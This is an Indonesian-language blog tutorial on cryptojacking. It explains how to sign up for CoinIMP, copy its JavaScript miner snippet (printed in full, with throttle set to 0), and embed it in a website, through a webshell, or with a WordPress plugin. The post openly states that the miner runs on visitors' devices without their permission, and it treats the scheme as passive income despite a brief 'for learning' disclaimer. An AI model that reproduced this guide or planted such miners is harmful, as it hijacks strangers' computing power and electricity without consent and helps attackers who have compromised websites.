---
title: '[Update] Tutorial Cryptojacking | Ilegal Mining'
date: '2019-01-13T05:40:00+07:00'
lastmod: '2019-01-13T05:40:00+07:00'
url: /update-tutorial-cryptojacking-ilegal-mining/
author: Danang Avan Maulana
categories:
- Cryptocoin
- Cryptocurency
- Cryptojacking
- Javascript
tags: []
description: Pada kesempatan kali ini saya akan menuliskan bagaimana cara seseorang menambang sebuah mata uang kripto (cryptocurrency) pada device…
wp_id: 2686
authors:
- dalpan
---

[![](tutorial-cryptojacking-tegal1337-0ad416.png)](tutorial-cryptojacking-tegal1337-0ad416.png)

Pada kesempatan kali ini saya akan menuliskan bagaimana cara seseorang menambang sebuah mata uang kripto (cryptocurrency) pada device orang lain dengan memanfaatkan javascript. Saya menulis artikel ini bertujuan untuk pembelajaran sebagai penambah pengetahuan karena teknik ini bisa dikatakan sebagai teknik yang sangat curang. So, saya tidak bertanggung jawab dengan suatu hal yang terjadi nantinya.

Untuk cara kerja teknik ini sangatlah simpel, pada saat seseorang mengunjungi website kita, secara otomatis script penambang akan berjalan pada device tanpa izin si pengunjung.

Langung ke inti pembahasan, hal pertama yang kalian butuhkan adalah

- Akun coinimp.com
- Web / Webshell

Langkah pertama membuat akun coinimp.com

- Buka website officialnya <https://www.coinimp.com/>
- Daftar akun seperti biasa
- Kemudian klik dashboard
- Klik Add New Site

[![](Screenshot_2019-10-03-Dashboard-CoinIMP-281-29-c8964b.png)](Screenshot_2019-10-03-Dashboard-CoinIMP-281-29-c8964b.png)

Langkah kedua kustomisasi Javascript Code

- Untuk kamu yang menggunakan webshell, Klik Get the code

[![](Screenshot_2019-10-03-Dashboard-CoinIMP-282-29-acecf2.png)](Screenshot_2019-10-03-Dashboard-CoinIMP-282-29-acecf2.png)

```
<
<script>
    var _client = new Client.Anonymous('ganti dengan site key kamu', {
        throttle: 0, c: 'w'
    });
    _client.start();
    _client.addMiningNotification("Top", "This site is running JavaScript miner from coinimp.com", "#cccccc", 40, "#3d3d3d");

</script>
```

- Copy semua script tersebut, dan pasang diantara tag
- Untuk yang menggunakan wordpress, kamu bisa download terlebih dahulu plugin miningnya

[![](Screenshot_2019-10-03-Dashboard-CoinIMP-a00243.png)](Screenshot_2019-10-03-Dashboard-CoinIMP-a00243.png)

- Upload plugin tersebut dan aktifkan
- Atur Site key nya, kamiu bisa lihat di dahsboard coinimp nya
- Kemudian atur sesuai keinginanmu
- Klik Save Settings

Sampai sini seharusnya kita sudah selesai. Selanjutnya kita hanya tinggal menunggu sambil tiduran 😀 sekiranya sampai disini saja artikel tentang Tutorial Cryptojacking. Jika kalian suka bagikan postingan ini dan jika kalian merasa kurang paham bisa bertanya pada kolom komentar dibawah.

Sekian 🙂
